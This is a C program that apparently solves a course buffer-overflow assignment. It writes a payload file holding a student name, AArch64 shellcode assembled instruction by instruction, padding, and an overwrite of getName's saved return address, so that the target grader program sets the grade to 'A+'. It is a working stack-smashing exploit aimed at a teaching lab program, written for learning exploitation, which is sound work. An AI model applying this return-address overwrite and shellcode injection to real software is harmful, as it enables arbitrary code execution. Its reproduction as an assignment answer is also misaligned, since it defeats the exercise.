#include <stdio.h>
#include "miniassembler.h"

int main(void) {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData, shellcode_addr, pc_addr;
    unsigned int uiData;
    char name[] = "Lakshit";

    psFile = fopen("dataAplus", "w");

    /* Write name and null terminator, then pad */
    fwrite(name, sizeof(char), sizeof(name), psFile);
    padding = (4 - (sizeof(name) % 4)) % 4;
    for (i = 0; i < padding; i++) {
        putc('\0', psFile);
    }

    shellcode_addr = 0x420058UL + sizeof(name) + padding;

    /* mov w1, #0x41 ('A') */
    uiData = MiniAssembler_mov(1, 0x41);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* adr x0, 0x420044 */
    pc_addr = shellcode_addr + 1U * sizeof(unsigned int);
    uiData = MiniAssembler_adr(0, 0x420044UL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* strb w1, [x0] */
    uiData = MiniAssembler_strb(1, 0);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* mov w1, #0x2B ('+') */
    uiData = MiniAssembler_mov(1, 0x2B);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* strb w1, [x0, 1] */
    uiData = MiniAssembler_strb_offset(1, 0, 1);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* b 0x40089c (<main+64>) */
    pc_addr = shellcode_addr + 5U * sizeof(unsigned int);
    uiData = MiniAssembler_b(0x40089cUL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* Pad before overwriting getName's x30 */
    for (i = 0; i < (48 - sizeof(name) - padding - 6U * sizeof(unsigned int)); i++) {
        putc('\0', psFile);
    }

    /* Overwrite getName's x30 */
    ulData = shellcode_addr;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}